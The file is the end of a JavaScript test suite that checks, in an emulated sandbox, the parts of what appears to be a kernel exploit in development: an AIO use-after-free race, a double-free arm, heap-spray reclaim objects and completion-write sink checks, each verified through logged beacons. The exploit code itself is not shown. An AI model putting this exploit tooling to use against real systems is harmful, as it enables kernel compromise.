// --- T18: eu_result_distribution (the matrix's claims-vs-EBUSY gate) --------
{
  const sb = makeSandbox();
  const eu = sb.eu;
  const resAddr = sb.malloc(8 * 4);
  const words = [0, 0, eu.EU_AIO.EBUSY, eu.EU_AIO.EBUSY, eu.EU_AIO.EBUSY,
    eu.EU_AIO.ID_INVALID, eu.EU_AIO.RES_SENTINEL, 0x1234];
  words.forEach((w, i) => sb.w32(resAddr + i * 4, w));
  const d = eu.eu_result_distribution(resAddr, 8);
  expect('T18 distribution grades del/ebusy/invalid/unwritten/other',
    d.deleted === 2 && d.ebusy === 3 && d.invalid === 1 && d.unwritten === 1 && d.other === 1,
    JSON.stringify(d));
  expect('T18 distribution beaconed (EU_662 dist)',
    !!findBeacon(sb.beacons, 'EU_662', /dist del=2\|ebusy=3/), 'grade beacon');
  // the race arm wires it end to end: 160 deletes -> a distribution beacon
  const sb2 = makeSandbox({ aliasMode: 'fixed' });
  sb2.eu.eu_race_entry_uaf({ ids: 8, deleteRounds: 20, sprayCount: 8 });
  const dist = findBeacon(sb2.beacons, 'EU_662', /of=160/);
  expect('T18 race arm beacons the 160-delete distribution', !!dist,
    dist ? dist.data.slice(0, 70) : 'missing');
}

// --- T19: reclaim dispatch honesty (reclaimObject gap beaconed) -------------
{
  const sb = makeSandbox({ aliasMode: 'fixed' });
  const eu = sb.eu;
  eu.eu_race_entry_uaf({ ids: 4, deleteRounds: 2, sprayCount: 8, reclaimObject: 'socketpair' });
  expect('T19 reclaimObject!=rthdr58 beacons the in-clone gap (no silent rthdr58)',
    !!findBeacon(sb.beacons, 'EU_RECLAIM', /object=socketpair/), 'reclaim dispatch honest');
}

// --- T20: eu_run beacon reports the fire config -----------------------------
{
  const sb = makeSandbox({ aliasMode: 'fixed' });
  const eu = sb.eu;
  eu.eu_run({ raceShape: 'entryUaf', ids: 4, deleteRounds: 2, sprayCount: 8 });
  const run = findBeacon(sb.beacons, 'EU_RUN', /shape=entryUaf/);
  expect('T20 RUN beacon reports mech/reqLayout/reclaim/sprayPhase + EU_TUNING',
    !!run && /mech=thrCreate/.test(run.data) && /reqLayout=workerpark/.test(run.data) &&
    /reclaim=rthdr58/.test(run.data) && /sprayPhase=postPoll/.test(run.data) &&
    /waiters=18 requests=13/.test(run.data),
    run ? run.data.slice(0, 100) : 'missing');
}

// --- T21: completion-time sink check (@reviewer's #6 precision) -------------
{
  const sb = makeSandbox();
  const eu = sb.eu;
  const sink = sb.malloc(0x40);
  sb.w32(sink, 0x42424242); // simulate the kernel's completion write landing in our sink
  const b = eu.eu_check_sink(sink, 'unit');
  expect('T21 eu_check_sink reads the completion byte + grades layout_ok',
    b === 0x42 && !!findBeacon(sb.beacons, 'EU_SINK', /unit\|completion_byte=0x42\|layout_ok_at_completion/),
    'ok path');
  const sink2 = sb.malloc(0x40);
  const b2 = eu.eu_check_sink(sink2, 'unit2');
  expect('T21 eu_check_sink beacons EMPTY when completion wrote elsewhere',
    b2 === 0 && !!findBeacon(sb.beacons, 'EU_SINK', /EMPTY/), 'empty path');
  // wired into both arms. The emu does not simulate the AIO completion write, so
  // the race/DF sinks read empty -- the assertion is that the check RUNS + beacons.
  const sbR = makeSandbox({ aliasMode: 'fixed' });
  sbR.eu.eu_race_entry_uaf({ ids: 4, deleteRounds: 2, sprayCount: 8 });
  expect('T21 race arm checks the sink at completion',
    !!findBeacon(sbR.beacons, 'EU_SINK', /race/), 'wired in eu_race_entry_uaf');
  const sbD = makeSandbox({ aliasMode: 'fixed' });
  sbD.eu.eu_df_delete_delete({ deleteDeleteCount: 2, sprayCount: 8 });
  expect('T21 DF arm checks the sink at completion',
    !!findBeacon(sbD.beacons, 'EU_SINK', /df/), 'wired in eu_df_delete_delete');
}

// ---------------------------------------------------------------------------
console.log('\n== ' + passed + ' passed, ' + failed + ' failed ==');
process.exit(failed === 0 ? 0 : 1);